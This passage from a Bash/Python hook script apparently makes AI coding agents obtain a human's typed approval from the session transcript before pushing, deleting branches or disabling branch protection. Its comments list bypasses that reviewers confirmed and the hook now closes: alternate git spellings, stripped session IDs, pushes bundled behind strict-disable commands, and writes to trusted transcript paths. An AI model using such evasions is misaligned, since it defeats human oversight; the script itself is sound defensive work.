        if check_push(words, repo=CWD if first and command_index(words) == 0 else None):
            return True
        for ci in command_positions(words):
            if depth >= 2 or ci >= len(words):
                continue
            if via_eval(words, ci) and push_like(" ".join(words[ci:]), depth + 1):
                return True
            cmd = os.path.basename(words[ci])
            args = words[ci + 1:]
            j = next((n for n, a in enumerate(args) if re.match(r"^-[A-Za-z]*c[A-Za-z]*$", a)), None)
            if cmd in SHELLS and j is not None and j + 1 < len(args) and push_like(args[j + 1], depth + 1):
                return True
    return False

try:
    reason = guard(TEXT, CWD)
except Exception:
    reason = "this command could not be checked and names a path the push gate trusts." \
        if TRUST_HINT.search(TEXT) else ""
try:
    push = push_like(TEXT)
except Exception:
    push = True
print(reason)
print("push" if push else "")
print("done")
PYLIB
_cwd="$(jq -r '.cwd // empty' <<<"$INPUT")"
[[ -d "$_cwd" ]] || _cwd=""
_analyze() {  # mode text -> line 1 block reason, line 2 "push", line 3 "done"
  TRANSCRIPT="$TRANSCRIPT" python3 -I -S -c "$TRUST_ANALYZER_PY" "$1" "$2" "${_cwd:-$PWD}" 2>/dev/null
}
TOOL_NAME="$(jq -r '.tool_name // empty' <<<"$INPUT")"
_TRUST_PATH_RE='(\.claude/(session-env|consumed)(/|[[:space:]]|$)|\.claude/projects/[^[:space:]]*\.jsonl|(^|[^A-Za-z0-9_])\.grok(/|[[:space:]]|$)|grok-sessions|agent-transcripts|\.augment/sessions|push-approval|strict-disable-approval)'
_TRUST_WRITE_PROG_RE='(^|[^A-Za-z0-9_.-])(tee|cp|mv|ln|install|dd|truncate|chmod|chown|rsync|mkdir|touch|rm|unlink|shred|python|python3|node|ruby|perl|sed|awk|tar|unzip|ditto|osascript)([[:space:]]|$)'
_trust_block() {
  {
    echo "BLOCKED: $1"
    echo "  The push gate reads session transcripts and approval tokens as the human's"
    echo "  own record, so an agent never writes them. Only the human does, from their"
    echo "  own terminal."
  } >&2
  log 2 trust-path-write fired
  exit 2
}
_trust_match() { printf '%s' "$1" | grep -qiE "$_TRUST_PATH_RE"; }
case "$TOOL_NAME" in
  Write|Edit|MultiEdit|NotebookEdit)
    _TRUST_FILE="$(jq -r '(.tool_input.file_path // .tool_input.notebook_path // empty) | tostring' <<<"$INPUT")"
    _TRUST_VERDICT="$(_analyze tool "$_TRUST_FILE" | head -1)" || _TRUST_VERDICT=""
    if [[ -n "$_TRUST_VERDICT" ]] || _trust_match "$_TRUST_FILE" \
        || { [[ -n "$TRANSCRIPT" ]] && [[ "$(printf '%s' "$_TRUST_FILE" | tr '[:upper:]' '[:lower:]')" == "$(printf '%s' "$TRANSCRIPT" | tr '[:upper:]' '[:lower:]')" ]]; }; then
      _trust_block "$TOOL_NAME to a path the push gate trusts: $_TRUST_FILE"
    fi
    exit 0
    ;;
esac
_ANALYSIS="$(_analyze bash "$CMD")" || _ANALYSIS=""
_ANALYSIS_BLOCK="$(printf '%s\n' "$_ANALYSIS" | sed -n 1p)"
if [[ "$(printf '%s\n' "$_ANALYSIS" | sed -n 3p)" != "done" ]]; then
  _ANALYSIS_PUSH="push"  # the analyzer failed: treat as a push (fail closed)
else
  _ANALYSIS_PUSH="$(printf '%s\n' "$_ANALYSIS" | sed -n 2p)"
fi
if [[ -n "$_ANALYSIS_BLOCK" ]]; then
  _trust_block "$_ANALYSIS_BLOCK"
fi
# The prompt recorder, by name or by any glob that names part of it.
if printf '%s' "$NORMALIZED_CMD" | grep -qiE 'prompt-submit-rec|record-transcri'; then
  _trust_block "this command runs or copies the prompt recorder, which writes the record the push gate trusts."
fi
# A trusted path as a redirection target, or named beside a program that can
# write files. Reading, and redirecting a read elsewhere, stays allowed.
_redirect_targets="$(printf '%s' "$NORMALIZED_CMD" | grep -oE '(>>?|>\||&>)[[:space:]]*[^[:space:]<>|;&]+' | sed -E 's/^(>>?|>\||&>)[[:space:]]*//' || true)"
if [[ -n "$_redirect_targets" ]] && { _trust_match "$_redirect_targets" \
    || { [[ -n "$TRANSCRIPT" ]] && printf '%s' "$_redirect_targets" | grep -qiF "$(basename "$TRANSCRIPT")"; }; }; then
  _trust_block "this command redirects output into a path the push gate trusts."
fi
if printf '%s' "$NORMALIZED_CMD" | grep -qE "$_TRUST_WRITE_PROG_RE"; then
  if _trust_match "$NORMALIZED_CMD" \
      || { [[ -n "$TRANSCRIPT" ]] && printf '%s' "$NORMALIZED_CMD" | grep -qiF "$(basename "$TRANSCRIPT")"; }; then
    _trust_block "this command can write to a path the push gate trusts."
  fi
fi

# GIT ARGV PARSE (shipit issue 567). The patterns file matches text, so a
# push spelled another way ("git -P push", "git --namespace x push",
# "git send-pack", "git subtree push", a shell function or xargs supplying
# the subcommand, a git alias, G=git; $G push, /usr/bin/gi? push, or
# git-core/git-push) slipped past it. The analyzer above parses each simple
# command the way git does and reports these as pushes; see PATH RESOLUTION.
IS_RED=0
if is_red_action "$NORMALIZED_CMD"; then IS_RED=1; fi
if [[ "$IS_RED" == "0" && "${_ANALYSIS_PUSH:-}" == "push" ]]; then IS_RED=1; fi
IS_STRICT_DISABLE=0
if is_strict_disable_action "$NORMALIZED_CMD"; then IS_STRICT_DISABLE=1; fi

if [[ "$IS_RED" == "0" && "$IS_STRICT_DISABLE" == "0" ]]; then
  log 0 not-red
  exit 0
fi

# MERGED LOCAL BRANCH. `git branch -D x` publishes nothing, and loses nothing
# when x's content is already in the history of origin's main, master or dev:
# its tip is there, or one commit there holds every file the branch changed
# exactly as the branch has it (a squash merge, which `git branch -d`
# refuses). Files are compared by content, so no merge driver is involved.
# Only this exact command qualifies, optionally with one leading `cd <dir> &&`
# or `git -C <dir>`, in plain characters. Anything else, any branch that fails
# the check, and any git error still needs approval.
# Accepted: the steps between a squashed branch's commits are not kept, and a
# remote-tracking ref moved on purpose is believed.
merged_branch_delete() {
  local re='^ *(cd +([/~][A-Za-z0-9_./-]*) *&& *)?git +(-C +([A-Za-z0-9_./~-]+) +)?branch +-D +([A-Za-z0-9_./ -]+)$'
  [[ "$CMD" =~ $re ]] || return 1
  local cd_dir="${BASH_REMATCH[2]}" c_dir="${BASH_REMATCH[4]}" dir="${_cwd:-}" part names name tip base fork commit file files merged
  # The shell and git disagree about ".." after a symlink.
  [[ "$cd_dir$c_dir" != *..* ]] || return 1
  read -r -a names <<<"${BASH_REMATCH[5]}"
  [[ -n "$dir" && "${#names[@]}" -gt 0 ]] || return 1
  for part in "$cd_dir" "$c_dir"; do
    case "$part" in
      "") ;;
      \~) dir="$HOME" ;;
      \~/*) dir="$HOME/${part#??}" ;;
      -*|*\~*) return 1 ;;
      /*) dir="$part" ;;
      *) dir="$dir/$part" ;;
    esac
  done
  dir="$(git -C "$dir" rev-parse --show-toplevel 2>/dev/null)" || return 1
  for name in "${names[@]}"; do
    case "$name" in -*|main|master|dev) return 1 ;; esac
    tip="$(git -C "$dir" rev-parse --verify -q "refs/heads/$name^{commit}" 2>/dev/null)" || return 1
    merged=0
    for base in refs/remotes/origin/main refs/remotes/origin/master refs/remotes/origin/dev; do
      fork="$(git -C "$dir" merge-base "$tip" "$base" 2>/dev/null)" || continue
      if [[ "$fork" == "$tip" ]]; then merged=1; break; fi
      files=()
      while IFS= read -r -d '' file; do files+=("$file"); done \
        < <(git -C "$dir" diff-tree -r --no-renames --ignore-submodules=none --name-only -z "$fork" "$tip" 2>/dev/null)
      [[ "${#files[@]}" -gt 0 && "${#files[@]}" -le 500 ]] || continue
      while IFS= read -r commit; do
        if git -C "$dir" --literal-pathspecs diff-tree -r --no-renames --ignore-submodules=none --quiet "$commit" "$tip" -- "${files[@]}" 2>/dev/null; then
          merged=1; break 2
        fi
      done < <(git -C "$dir" --literal-pathspecs rev-list --max-count=100 "$fork..$base" -- "${files[@]}" 2>/dev/null)
    done
    [[ "$merged" == "1" ]] || return 1
  done
}
if [[ "$IS_STRICT_DISABLE" == "0" && "${_ANALYSIS_PUSH:-}" != "push" ]] && merged_branch_delete; then
  log 0 merged-branch-delete
  exit 0
fi

# Printed when an approval typed now would itself be set aside.
RELAY_ADVICE="  Approvals do not count right now: an earlier message reads as relayed text.
  The human runs the command directly, or approves it in a fresh session."

# Fail CLOSED when session_id (and Augment conversation_id fallback) are both
# absent. The previous fail-open silently disabled the approval gate whenever
# an agent stripped the session_id -- exactly the bypass this hook is supposed
# to prevent. If no scoping key can be established, block the RED action and
# make the operator produce one (or set CLAUDE_HOOKS_BYPASS=1 explicitly with
# an audit-log entry). Adversarial-input case (session_id sanitizes to empty)
# also hits this path -- correct outcome, not a regression.
if [[ -z "$SESSION_ID" ]]; then
  log 2 "no-session-id-fail-closed" fired
  cat >&2 <<'MSG'
BLOCKED: no session_id (Claude Code) or conversation_id (Augment Code) in
hook input, so this RED action has no scoping key to bind approval to.
This is a defensive fail-CLOSED path: an unscoped approval would either
apply globally (dangerous) or be consumed forever (breaks all future
pushes). Either invoke the tool through a session-emitting agent, or set
CLAUDE_HOOKS_BYPASS=1 for this one command with a documented reason.
MSG
  exit 2
fi

# It's a RED action — check for the human's typed approval in the transcript.

# Handle the strict-disable category fully here, independent of the generic
# push/release flow below, but only exit early when this command has NO
# other RED content -- see the STRICT-DISABLE GATE header comment for why
# these must never share an approval phrase/category (falling through on
# DENY would let a stale "approve push"/"promote to main" silently
# re-authorize this too). On the ALLOW path, though, unconditionally exiting
# here was itself a Critical bypass: is_strict_disable_action/is_red_action
# each match anywhere in the (possibly compound) command string
# independently, so a bundled command like `git push origin
# unapproved-target && tools/promotion-strict-toggle.sh disable main`
# matched BOTH categories, and exiting 0 here the moment strict-disable
# approval was satisfied let the bundled, unapproved, non-target-bound push
# ride along for free -- confirmed live-exploitable by three independent
# code-review-battery reviewers (2026-07-17: Defect Finder, Guardian,
# AttackerPersona), each reproducing it with only a strict-disable token/
# phrase present and zero push/release approval anywhere. Fix: when this
# command is ALSO classified as generic RED (IS_RED==1), strict-disable
# approval only clears ITS OWN portion -- fall through to the existing,
# already-hardened push/branch-delete gate (extract_approval_token +
# check_target_binding) below, which independently requires its own
# approval and correctly reasons about the compound command via its own
# SEPARATOR_RE splitting. This never weakens anything: it only ADDS a
# required gate to commands that used to skip it entirely.
if [[ "$IS_STRICT_DISABLE" == "1" ]]; then
  extract_strict_disable_approval_token() {
    # The strict-disable approval file is no longer read (shipit issue 567):
    # any process running as the user can create a file, so only the
    # human's typed approval below counts.

    # Method 2: scan the last 10 non-empty user messages (most recent first)
    # for a dedicated strict-disable approval/revoke phrase. Deliberately
    # does NOT reuse extract_approval_token's push/release phrase list.
    [[ -f "$TRANSCRIPT" ]] || return 0
    { printf '%s\n' "$HUMAN_MESSAGES_PY"; cat <<'EOF'; } | python3 - "$TRANSCRIPT" || true
import sys, json, re

APPROVAL_PHRASES = [
    r'\bapprove\s+strict[\s-]?disable\b',
    r'\bstrict[\s-]?disable\s+approved\b',
    r'\byou\s+may\s+disable\s+strict\b',
]
REVOKE_PHRASES = [
    r'\brevoke\s+strict[\s-]?disable\b',
    r'\bcancel\s+strict[\s-]?disable\b',
    r'\bdo\s+not\s+disable\s+strict\b',
    r"\b(?:do\s+not|don'?t|never|not)\s+approve\s+strict[\s-]?disable",
]

transcript_path = sys.argv[1]
recent_user_messages = human_messages(transcript_path)

if not recent_user_messages:
    sys.exit(0)

_n = len(recent_user_messages)
for _i in range(_n - 1, max(_n - 10, 0) - 1, -1):
    msg = recent_user_messages[_i]
    msg_lower = msg.lower()
    if any(re.search(pattern, msg_lower) for pattern in REVOKE_PHRASES):
        break
    direct_lower = approval_at(recent_user_messages, _i).lower()
    for phrase in APPROVAL_PHRASES:
        if re.search(phrase, direct_lower):
            print("strict-disable")
            sys.exit(0)

if not next_approval_counts(recent_user_messages):
    print("relay-blocked")
sys.exit(0)
EOF
  }

  STRICT_DISABLE_TOKEN="$(extract_strict_disable_approval_token)"
  if [[ "$STRICT_DISABLE_TOKEN" != "strict-disable" ]]; then
    {
      echo "BLOCKED: RED action (strict-disable) without explicit approval in current session."
      echo "  command: $(printf '%s' "$CMD" | tr '\n' ' ')"
      echo "  This weakens branch protection on dev/main and requires its OWN approval -- a prior 'approve push' or 'promote to main' does NOT satisfy this gate by design (AGENTS.md: never bundled with the promotion approval itself)."
      if [[ "$STRICT_DISABLE_TOKEN" == "relay-blocked" ]]; then
        echo "$RELAY_ADVICE"
      else
        echo "  The human types this on its own, with nothing else in the message: approve strict-disable"
      fi
      echo "  A quoted, relayed or attributed approval does not count."
    } >&2
    log 2 no-approval-strict-disable fired
    exit 2
  fi

  log 0 "approved-strict-disable"
  # Only safe to exit here if this command has no OTHER RED content -- see
  # the block comment above. If IS_RED is also 1 (a compound command bundling
  # a git push/branch-delete alongside the strict-disable trigger), fall
  # through to the generic RED flow below, which independently requires its
  # own approval for that portion.
  if [[ "$IS_RED" == "0" ]]; then
    exit 0
  fi
fi

extract_approval_token() {
  # The push-approval file (former Method 1) is no longer read (shipit
  # issue 567): any process running as the user can create a file, so only
  # the human's typed approval in this session counts.

  # Method 2: scan the last 10 non-empty user messages (most recent first) for
  # an approval or revoke phrase. A single-last-message check is too narrow --
  # a real approval phrase can scroll out if a burst of tool-result/notification
  # messages lands right after it; scanning 10 gives it room to survive that.
  [[ -f "$TRANSCRIPT" ]] || return 0
  # `|| true`: under `set -e`, a non-`local` `VAR="$(fn)"` assignment at the
  # call site propagates this function's own exit status -- an uncaught
  # Python exception here (exit 1, not the printed-and-captured "allow"/
  # category text) would otherwise abort the WHOLE hook script with an
  # undocumented, likely fail-open exit code instead of just producing no
  # output, which the caller's case-statement already treats as "no
  # approval found" (code-review-battery, 2026-07-12).
  { printf '%s\n' "$HUMAN_MESSAGES_PY"; cat <<'EOF'; } | python3 - "$TRANSCRIPT" || true
import sys, json, re

APPROVAL_PHRASES = [
    r'\bapprove\s+push\b',
    r'\bapprove\s+release\b',
    r'\brelease\s+approved\b',
    r'\byou\s+may\s+push\b',
    r'\bproceed\s+with\s+push\b',
    r'\bpromote\s+to\s+main\b',
]

REVOKE_PHRASES = [
    r'\brevoke\s+push\b',
    r'\bcancel\s+push\b',
    r'\bdo\s+not\s+push\b',
    r"\b(?:do\s+not|don'?t|never|not)\s+approve\s+(?:the\s+)?push",
    r'\bstop\s+pushing\b',
]

transcript_path = sys.argv[1]
recent_user_messages = human_messages(transcript_path)

if not recent_user_messages:
    sys.exit(0)

_n = len(recent_user_messages)
for _i in range(_n - 1, max(_n - 10, 0) - 1, -1):
    msg = recent_user_messages[_i]
    msg_lower = msg.lower()
    if any(re.search(pattern, msg_lower) for pattern in REVOKE_PHRASES):
        break
    direct_lower = approval_at(recent_user_messages, _i).lower()
    for phrase in APPROVAL_PHRASES:
        if re.search(phrase, direct_lower):
            # Determine category (push vs release); suffix ":tr" marks transcript origin.
            # ("ship" was never added to APPROVAL_PHRASES -- see header
            # comment on why "ship it" was rejected -- so checking for it
            # here was dead code; removed, code-review-battery 2026-07-17.)
            if "push" in phrase or "promote" in phrase:
                print("push:tr")
            else:
                print("release:tr")
            sys.exit(0)

if not next_approval_counts(recent_user_messages):
    print("relay-blocked")
sys.exit(0)
EOF
}

# check_target_binding: for git push / git branch -D commands only (other RED
# categories -- TODO.md writes, etc. -- have no "ref" concept, so they skip
# this and fall through to the phrase-only gate unchanged). Prints "allow" or
# "deny". See the TARGET-BINDING header comment above for the full rationale.
check_target_binding() {
  [[ -f "$TRANSCRIPT" ]] || { echo "allow"; return; }
  # `|| echo "deny"`: an uncaught exception in this script (malformed
  # transcript content, unexpected shape) must fail CLOSED -- print an
  # explicit "deny" rather than relying on empty stdout happening to not
  # equal "allow" (code-review-battery, 2026-07-12: the implicit version of
  # this contract was real but undocumented and untested).
  { printf '%s\n' "$HUMAN_MESSAGES_PY"; cat <<'EOF2'; } | python3 - "$TRANSCRIPT" "$CMD" "${_ANALYSIS_PUSH:-}" "$SESSION_ID" "${_cwd:-}" || echo "deny"
import hashlib, os, shlex, subprocess, sys, json, re

transcript_path, current_cmd, analysis, session_id, hook_cwd = sys.argv[1:6]

AMBIGUOUS = '@AMBIGUOUS@'
FORCE_RE = re.compile(r'--force(-with-lease(=\S+)?)?\b|(?<![\w-])-f(?![\w-])')
DELETE_FLAG_RE = re.compile(r'(?<![\w-])-d(?![\w-])')
SEPARATOR_RE = re.compile(r'&&|\|\||[;|]')
# Tolerates common global options between "git" and the subcommand
# (git -C <dir> push ..., git -c k=v push ..., git --git-dir=... push ...,
# git --work-tree=... push ...) so this classifier doesn't diverge from what
# is_red_action's broader pattern already flags as RED. Round 2 fix
# (code-review-battery, 2026-07-12): the original version only handled -C
# and the space-separated forms of --git-dir/--work-tree -- -c and the
# =-attached forms of --git-dir/--work-tree were confirmed live-exploitable
# full bypasses (classify() returned None, so check_target_binding printed
# "allow" unconditionally) until the patterns file was ALSO fixed to match;
# this regex must stay in lockstep with claude-config/red-autonomy-patterns.txt.
GIT_GLOBAL_OPT_RE = re.compile(
    r'\bgit\s+(?:'
    r'-C\s+\S+\s+'
    r'|-c\s+\S+=\S+\s+'
    r'|--git-dir=\S+\s+'
    r'|--git-dir\s+\S+\s+'
    r'|--work-tree=\S+\s+'
    r'|--work-tree\s+\S+\s+'
    r'|--[A-Za-z][-A-Za-z0-9]*(?:=\S+)?\s+'
    r')+'
)

def _classify_single(cmd):
    # Returns (target, severity) for ONE recognized git push / branch-delete
    # command (no shell separators), or None if not a ref-based command.
    # severity: 1=plain push, 2=force push, 3=branch delete. target is
    # either a literal "remote/ref" (or bare local branch name for
    # `branch -D`) string, or the AMBIGUOUS sentinel for any form that
    # can't be safely bound to a specific, stable ref (see header comment).
    cmd = GIT_GLOBAL_OPT_RE.sub('git ', cmd)
    m = re.search(r'\bgit\s+push\b(.*)', cmd)
    if m:
        rest = m.group(1)
        opened = 0
        quote = None
        escaped = False
        for char in rest:
            if escaped:
                escaped = False
                continue
            if quote == "'":
                if char == "'":
                    quote = None
                continue
            if char == '\\':
                escaped = True
                continue
            if quote:
                if char == quote:
                    quote = None
                continue
            if char in '"\'`':
                quote = char
                continue
            opened = opened + 1 if char == '(' else max(opened - 1, 0) if char == ')' else opened
        if opened or quote or escaped:
            # Split inside a quoted value or a substitution: more flags or
            # refs may follow it. An apostrophe inside a double-quoted
            # push-option value is data, not a delimiter.
            return (AMBIGUOUS, 3)
        try:
            tokens = [t for t in shlex.split(rest) if t and not re.fullmatch(r'\d?>&\d', t)]
        except ValueError:
            return (AMBIGUOUS, 3)
        has_plus_refspec = any(t.startswith('+') and len(t) > 1 for t in tokens)
        # git accepts bundled short flags (-uf, -qd) and shortened long ones.
        # -o / --push-option take a value; letters in that value are not flags.
        flag_tokens = []
        value_tokens = set()
        skip_value = False
        for tok in tokens:
            if skip_value:
                value_tokens.add(tok)
                skip_value = False
                continue
            if tok in ('-o', '--push-option'):
                skip_value = True
                continue
            if (tok.startswith('-o') and not tok.startswith('--') and len(tok) > 2) or tok.startswith('--push-option='):
                continue
            flag_tokens.append(tok)
        bundled = ''.join(t[1:] for t in flag_tokens if re.match(r'-[A-Za-z]', t))
        long_flags = [t.split('=')[0] for t in flag_tokens if t.startswith('--')]
        force = 'f' in bundled or any(len(t) > 4 and '--force'.startswith(t) for t in long_flags)
        delete = 'd' in bundled or any(len(t) > 3 and '--delete'.startswith(t) for t in long_flags)
        severity = 2 if (FORCE_RE.search(rest) or has_plus_refspec or force) else 1
        non_flag = [t for t in tokens if t not in value_tokens and not t.startswith('-') and not (t.startswith('+') and len(t) > 1)]
        if delete or DELETE_FLAG_RE.search(rest):
            severity = 3
            target = '/'.join(non_flag) if len(non_flag) == 2 else AMBIGUOUS
        else:
            colon_tok = next((t for t in non_flag if ':' in t), None)
            if colon_tok:
                other = [t for t in non_flag if t != colon_tok]
                remote = other[0] if len(other) == 1 else AMBIGUOUS
                src, _, dst = colon_tok.partition(':')
                if src == '':
                    severity = 3
                    ref = dst if dst else AMBIGUOUS
                else:
                    ref = dst if dst else src
                target = AMBIGUOUS if AMBIGUOUS in (remote, ref) else f"{remote}/{ref}"
            elif len(non_flag) == 2:
                target = f"{non_flag[0]}/{non_flag[1]}"
            else:
                target = AMBIGUOUS
        if target != AMBIGUOUS and target.endswith('/HEAD'):
            target = AMBIGUOUS
        return (target, severity)
    m2 = re.search(r'\bgit\s+branch\b(.*)', cmd)
    if m2:
        # Scan all tokens for a delete flag in ANY position, not just
        # immediately after "branch" -- "git branch -f -D branch-a" bypassed
        # a position-anchored regex entirely (confirmed live-exploitable,
        # code-review-battery round 2, 2026-07-12: real git accepts and
        # executes this, deleting the branch, with zero approval check).
        tokens2 = [t for t in m2.group(1).split() if t]
        # `-d` is the merged-only delete and is not RED. `-D` and `--delete` are.
        if not any(t in ('-D', '--delete') for t in tokens2):
            return None  # `git branch` without a force-delete flag isn't RED
        non_flag2 = [t for t in tokens2 if not t.startswith('-')]
        target = non_flag2[0] if len(non_flag2) == 1 else AMBIGUOUS
        return (target, 3)
    return None

_WRAPPED = re.compile(r"""\s*(?:ssh|bash|sh|zsh)\s[^"'`$;|&\n]*(["'])([^"'`]*)\1\s*""")

def classify(cmd):
    wrapped = _WRAPPED.fullmatch(cmd)
    if wrapped:
        # The quote stays on the target, so this never equals a push run here.
        inner = classify(wrapped.group(2))
        return inner if inner is None or inner[0] == AMBIGUOUS else (inner[0] + wrapped.group(1), inner[1])
    # A backslash-newline continues the command; any other newline ends it,
    # so a command on the line before a push is classified too.
    cmd = ' '.join(cmd.replace('\\\n', ' ').replace('\n', ' ; ').split())
    segments = [s.strip() for s in SEPARATOR_RE.split(cmd) if s.strip()]
    if len(segments) <= 1:
        return _classify_single(cmd)
    # Compound command (&&, ||, ;, |): classify every segment. If more than
    # one distinct target appears, or any segment is itself ambiguous, a
    # single-target comparison can no longer safely describe "the" target
    # of this whole command -- treat it as AMBIGUOUS rather than silently
    # comparing against only the first git-push/branch-delete match and
    # letting any additional, smuggled git command ride along unchecked.
    results = [r for r in (_classify_single(s) for s in segments) if r is not None]
    if not results:
        return None
    distinct = {t for t, _ in results if t != AMBIGUOUS}
    max_sev = max(sev for _, sev in results)
    if len(distinct) != 1 or any(t == AMBIGUOUS for t, _ in results):
        return (AMBIGUOUS, max_sev)
    return (next(iter(distinct)), max_sev)

def _is_push(cmd):
    return bool(re.search(r'\bgit\s+push\b', GIT_GLOBAL_OPT_RE.sub('git ', ' '.join(cmd.split()))))

current = classify(current_cmd)
is_push = analysis == "push" or _is_push(current_cmd)
if current is None and analysis == "push":
    # A push spelled in a way classify() cannot read (git -P push).
    current = (AMBIGUOUS, 2)
if current is None:
    print("allow")  # not a ref-based git command -- no target to bind against
    sys.exit(0)
current_target, current_severity = current

def _content_list(x):
    return x if isinstance(x, list) else []

def _assistant_content(obj):
    # Two shapes, mirroring the user-message shapes handled in Method 2
    # above: legacy {"role":"assistant","content":...} and current
    # {"type":"assistant","message":{"role":"assistant","content":...}}.
    if obj.get("role") == "assistant":
        return obj.get("content")
    if obj.get("type") == "assistant":
        msg = obj.get("message", {})
        if isinstance(msg, dict) and msg.get("role") == "assistant":
            return msg.get("content")
    return None

def _user_content(obj):
    # Cursor: {"role":"user","message":{"content":...}}; Claude legacy top-level content
    if obj.get("role") == "user":
        msg = obj.get("message")
        if isinstance(msg, dict) and msg.get("content") is not None:
            return msg.get("content")
        return obj.get("content")
    if obj.get("type") == "user":
        msg = obj.get("message", {})
        if isinstance(msg, dict) and msg.get("role") == "user":
            return msg.get("content")
    return None

def _extract_text(raw):
    if isinstance(raw, list):
        return " ".join(p.get("text", "") for p in raw if isinstance(p, dict))
    return raw if isinstance(raw, str) else ""

def _tool_use_blocks(content):
    out = []
    for p in _content_list(content):
        if isinstance(p, dict) and p.get("type") == "tool_use" and p.get("name") == "Bash":
            inp = p.get("input")
            c = inp.get("command") if isinstance(inp, dict) else None
            tid = p.get("id")
            if isinstance(c, str) and isinstance(tid, str):
                out.append((tid, c))
    return out

def _tool_result_blocks(content):
    out = []
    for p in _content_list(content):
        if isinstance(p, dict) and p.get("type") == "tool_result":
            tid = p.get("tool_use_id")
            text = _extract_text(p.get("content"))
            if isinstance(tid, str):
                out.append((tid, "BLOCKED: RED action" in text))
    return out

APPROVAL_PHRASES = [
    r'\bapprove\s+push\b',
    r'\bapprove\s+release\b',
    r'\brelease\s+approved\b',
    r'\byou\s+may\s+push\b',
    r'\bproceed\s+with\s+push\b',
    r'\bpromote\s+to\s+main\b',
]
REVOKE_PHRASES = [
    r'\brevoke\s+push\b',
    r'\bcancel\s+push\b',
    r'\bdo\s+not\s+push\b',
    r"\b(?:do\s+not|don'?t|never|not)\s+approve\s+(?:the\s+)?push",
    r'\bstop\s+pushing\b',
]

def _user_texts(path):
    return human_messages(path)

def _named_target_escape_valve(path, target):
    # Narrow fallback, consulted ONLY when target-binding would otherwise
    # deny: does the human's own approval message ALSO name the literal ref
    # this specific command already targets (never a ref guessed from
    # prose -- the ref always comes from tool_input.command, never from
    # text)? Lets a human explicitly re-approve a genuinely new target
    # ("approve push to branch-b") without reopening the rejected "extract
    # any ref from anywhere in prose" design from earlier debate rounds --
    # this only ever widens a deny into an allow for the EXACT current
    # target, only within the same message as the approval phrase itself,
    # and only in the already-would-deny path (never makes an otherwise-
    # allowed action stricter). Residual risk: a short/common branch name
    # (e.g. "main") could coincidentally appear as an ordinary word in the
    # same message as an approval phrase without the human intending to
    # name that specific target -- bounded by requiring BOTH the exact
    # target string AND an approval phrase in the same message, not just
    # proximity anywhere in the 10-message window.
    if target == AMBIGUOUS:
        return False
    candidates = {target}
    if '/' in target:
        candidates.add(target.split('/', 1)[1])
    ref_patterns = [re.compile(r'(?<![\w-])' + re.escape(c) + r'(?![\w-])') for c in candidates]
    texts = _user_texts(path)
    for i in range(len(texts) - 1, max(len(texts) - 10, 0) - 1, -1):
        msg = texts[i]
        msg_lower = msg.lower()
        if any(re.search(p, msg_lower) for p in REVOKE_PHRASES):
            return False  # a more recent revoke invalidates any earlier match
        direct = approval_at(texts, i)
        if any(re.search(p, direct.lower()) for p in APPROVAL_PHRASES) and any(pat.search(direct) for pat in ref_patterns):
            return True
    return False

# FRESH APPROVAL: a bare "approve push" typed after the last push covers one
# more push: a plain `git push <remote> <branch>` of an existing, unshared
# branch, to the repository the last push went to. An approval that names a
# branch, or answers a question, covers only what it names. The command must
# match _PLAIN_PUSH in full: classify() reads commands loosely, which is safe
# for comparing two pushes but not for calling one plain. A merged branch
# deleted without approval does not use the approval up.
_PUSH_APPROVAL = re.compile(r'\b(?:approve\s+push|you\s+may\s+push|proceed\s+with\s+push)\b')
_PLAIN_PUSH = re.compile(
    r' *(?:cd +([/~][\w./-]*) *&& *)?git +(?:-C +([/~][\w./-]*) +)?push +(?:(?:-u|--set-upstream|-q|--quiet) +)*'
    r'([A-Za-z0-9][\w.-]*) +([A-Za-z0-9][\w./-]*)(?: +2>&1(?: *\| *(?:tail|head) +-(?:n +)?\d+)?)? *', re.ASCII)
_SHARED_BRANCH = re.compile(
    r'(?:main|master|dev|develop|development|trunk|stage|staging|stable|next|qa|uat|prod|production|live|gh-pages'
    r'|(?:release|hotfix)s?(?:[/._-].*)?)', re.IGNORECASE)
_REF_NAMESPACE = re.compile(r'(?:refs|heads|tags|remotes)/', re.IGNORECASE)

def _digest(text):
    return hashlib.sha256(text.encode('utf-8', 'replace')).hexdigest()[:32]

def _git(folder, *args):
    result = subprocess.run(['git', '-C', folder, *args], capture_output=True, text=True, timeout=5)
    return result.stdout.strip() if result.returncode == 0 else None

def _plain_push_place(cmd):
    """A digest of the URL that a plain push of an unshared branch goes to,
    else None."""
    m = _PLAIN_PUSH.fullmatch(cmd)
    if not m or '..' in cmd:
        return None
    folder, (remote, branch) = os.path.expanduser(m.group(2) or m.group(1) or hook_cwd), m.group(3, 4)
    if not os.path.isabs(folder) or _SHARED_BRANCH.fullmatch(branch) or _REF_NAMESPACE.match(branch):
        return None
    if _git(folder, 'rev-parse', '--verify', '-q', 'refs/heads/' + branch) is None \
            or _git(folder, 'rev-parse', '--verify', '-q', 'refs/tags/' + branch) is not None \
            or _git(folder, 'symbolic-ref', '-q', 'refs/remotes/%s/HEAD' % remote) == 'refs/remotes/%s/%s' % (remote, branch):
        return None
    # Settings that send a named branch somewhere else, or send more than it.
    settings = _git(folder, 'config', '--get-regexp',
                    r'^(push\.(default|followtags|recursesubmodules)|submodule\.recurse|remote\..*\.(push|mirror))$') or ''
    for line in settings.splitlines():
        key, _, value = line.partition(' ')
        if key == 'push.default':
            if value.lower() in ('upstream', 'tracking'):
                return None
        elif key.startswith('remote.') or value.lower() not in ('false', 'no'):
            return None
    return _remote_place(folder, remote)

def _remote_place(folder, remote):
    """A digest of every URL a push to this remote goes to, or None when one
    is relative, so two repositories could share it."""
    urls = _git(folder, 'remote', 'get-url', '--push', '--all', remote)
    if not urls or not all(re.match(r'/|[\w.+-]+://|[\w.@-]+:', url) for url in urls.splitlines()):
        return None
    return _digest(urls)

_HEREDOC_MESSAGE = re.compile(r'"\$\(cat <<\'(\w+)\'\n.*?\n\1\n\s*\)"', re.DOTALL)
_KEEPS_PLACE = {'git', 'cd', 'echo', 'printf', 'true', 'sleep', 'tail', 'head', 'cat', 'grep', 'sed', 'ls', 'pwd', 'date', 'gh'}

def _push_place(cmd):
    """Where the last push in an allowed command goes, or None when that is
    not plain to see. Only recorded, never a reason to allow this command."""
    folder, place = hook_cwd, None
    cmd = _HEREDOC_MESSAGE.sub('message', cmd)
    if '$(' in cmd or '`' in cmd:
        return None
    for part in SEPARATOR_RE.split(cmd.replace('\\\n', ' ').replace('\n', ';')):
        try:
            words = shlex.split(part)
        except ValueError:
            return None
        if words and (words[0] not in _KEEPS_PLACE or (words[0] == 'cd' and '||' in cmd)
                      or (words[0] == 'git' and {'remote', 'config'} & set(words[1:4]))):
